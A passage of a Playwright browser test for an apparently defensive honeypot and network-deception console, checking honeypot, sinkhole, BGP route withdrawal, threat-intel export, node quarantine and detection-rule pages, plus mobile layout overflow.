  await personaDrawer.getByText('192.0.2.15', { exact: true }).waitFor();
  await personaDrawer.getByText('0.0.0.0 (通配)', { exact: true }).waitFor();
  await personaDrawer.getByRole('button', { name: '一键对齐配置' }).nth(1).click();
  await personaDrawer.getByRole('button', { name: '应用至节点' }).click();
  await personaDrawer.getByText(/已应用配置 · 一致性评分 100/).waitFor();
  const personaApply = writes.find((w) => w.path === '/personas/apply');
  assert.equal(personaApply.body.bind_ip, undefined);
  await page.locator('.arco-drawer:visible .arco-drawer-close-icon').last().click();

  await page.getByRole('button', { name: '创建蜜罐', exact: true }).click();
  const potModal = page.locator('.pot-editor');
  await potModal.locator('summary').click();
  await potModal.getByPlaceholder(/SSH-2\.0-OpenSSH/).fill(`SSH-2.0-${'a'.repeat(250)}`);
  await potModal.getByText(/≤253 字节/).waitFor();
  await potModal.getByRole('button', { name: '取消' }).click();

  // 4. P2 Steering: BGP /32 Peers + Withdraw-All + Dark-IP Catch-All
  await page.goto(base.origin + '/steering?tab=darkip');
  await page.getByText('全端口应答', { exact: true }).first().waitFor();
  await page.getByRole('button', { name: '空闲 IP 候选测算' }).click();
  await page.getByPlaceholder('目标网段 CIDR，如 192.0.2.0/28').fill('192.0.2.0/28');
  await page.getByRole('button', { name: '计算候选' }).click();
  await page.getByText('192.0.2.205').first().waitFor();
  await page.getByText('被动观测活跃主机').first().waitFor();
  const catchAllForm = page.locator('.arco-drawer:visible');
  await catchAllForm.locator('.arco-form-item').filter({ hasText: '承接引流 / 监听节点' }).locator('.arco-select-view').click();
  await page.locator('.arco-select-option:visible').filter({ hasText: 'web-dmz-01' }).click();
  await catchAllForm.locator('.arco-form-item').filter({ hasText: '未监听端口默认应答' }).locator('button[role="switch"]').click();
  await catchAllForm.getByPlaceholder('例如：220 ESMTP Service Ready').fill('220 Edge Sinkhole');
  await catchAllForm.getByRole('button', { name: /下发 1 个空闲 IP/ }).click();
  await catchAllForm.waitFor({ state: 'hidden' });
  const leasePost = writes.find((w) => w.path === '/steering/dark-ip/leases');
  assert.equal(leasePost.body.catch_all_ports, true);
  assert.equal(leasePost.body.catch_all_banner, '220 Edge Sinkhole');

  await page.getByRole('button', { name: 'BGP 路由宣告' }).click();
  await page.getByText('core-rr-dmz-01').waitFor();
  await page.getByText('已建立', { exact: true }).first().waitFor();
  await page.getByText('65000:666').first().waitFor();
  await page.getByText('2 条 /32').waitFor();
  await page.getByText('[2001:db8::254]:179').waitFor();
  await page.getByText('1 条 /128').waitFor();
  await page.getByText('TCP MD5 未生效').waitFor();
  await page.getByRole('button', { name: '撤回全部路由' }).first().click();
  await page.getByRole('button', { name: '确认撤回全部路由' }).click();
  await page.getByText('0 条 /32').waitFor();

  // 4b. v0.32.0 Intel EDL/STIX Exports, Scanners Stack Hint, Nodes Quarantine & YARA Detection Rules
  await page.goto(base.origin + '/intel');
  await page.getByRole('button', { name: '导出封禁 IP 列表 (EDL)' }).click();
  await page.getByRole('button', { name: '导出威胁情报 (STIX 2.1)' }).click();
  await page.waitForTimeout(100);
  assert.ok(writes.some((w) => w.path === '/intel/export/edl' && w.hours === '168'));
  assert.ok(writes.some((w) => w.path === '/intel/export/stix' && w.hours === '168'));

  await page.goto(base.origin + '/scanners');
  await page.getByText('高速扫描器').waitFor();

  await page.goto(base.origin + '/nodes');
  await page.locator('tr').filter({ hasText: 'mixed-edge-01' }).getByRole('button', { name: '隔离节点' }).click();
  await page.getByRole('button', { name: '确定' }).click();
  await page.getByText('已隔离').waitFor();
  await page.locator('tr').filter({ hasText: 'mixed-edge-01' }).getByRole('button', { name: '解除隔离' }).click();
  const unquarantineRes = page.waitForResponse((res) => res.request().method() === 'DELETE' && new URL(res.url()).pathname.endsWith('/nodes/node-mixed-edge-01/quarantine'));
  await page.getByRole('button', { name: '确定' }).click();
  await unquarantineRes;
  assert.ok(writes.some((w) => w.method === 'POST' && w.path === '/nodes/node-mixed-edge-01/quarantine'));
  assert.ok(writes.some((w) => w.method === 'DELETE' && w.path === '/nodes/node-mixed-edge-01/quarantine'));

  await page.goto(base.origin + '/detection-rules');
  await page.getByText('ATT&CK T1190').waitFor();
  await page.getByText('Engage EAC0005').waitFor();
  await page.getByText('布尔条件', { exact: true }).waitFor();
  await page.getByRole('button', { name: '自定义规则' }).click();
  const ruleModal = page.locator('.arco-modal:visible');
  await ruleModal.getByPlaceholder('留空默认全部命中，如 $p1 and any of ($s*)').fill('$p1');
  await ruleModal.getByRole('button', { name: '取消' }).click();

  // Light theme overflow check at 1440px
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth + 1), true);

  // 5. Dark theme + mobile viewport overflow check across key pages
  await page.getByRole('button', { name: '切换主题', exact: true }).click();
  await page.setViewportSize({ width: 390, height: 844 });
  for (const routePath of ['/decoys?tab=canary', '/events?view=raw', '/pots', '/steering?tab=darkip', '/intel', '/scanners', '/nodes', '/detection-rules']) {
    await page.goto(base.origin + routePath);
    await page.waitForTimeout(200);
    const ok = await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth + 1);
    assert.equal(ok, true, `Horizontal overflow on ${routePath} in dark mobile viewport`);
  }
  if (out) await page.screenshot({ path: join(out, 'v030-dark-390.png'), fullPage: true });

  assert.deepEqual(errors, []);
  console.log('PASS: v0.30.0 canary causal graph, event evidence artifacts, host personas coherence, BGP /32 sinkhole, dark-ip catch-all, and light/dark mobile overflow checks.');
} finally {
  await browser.close();
}
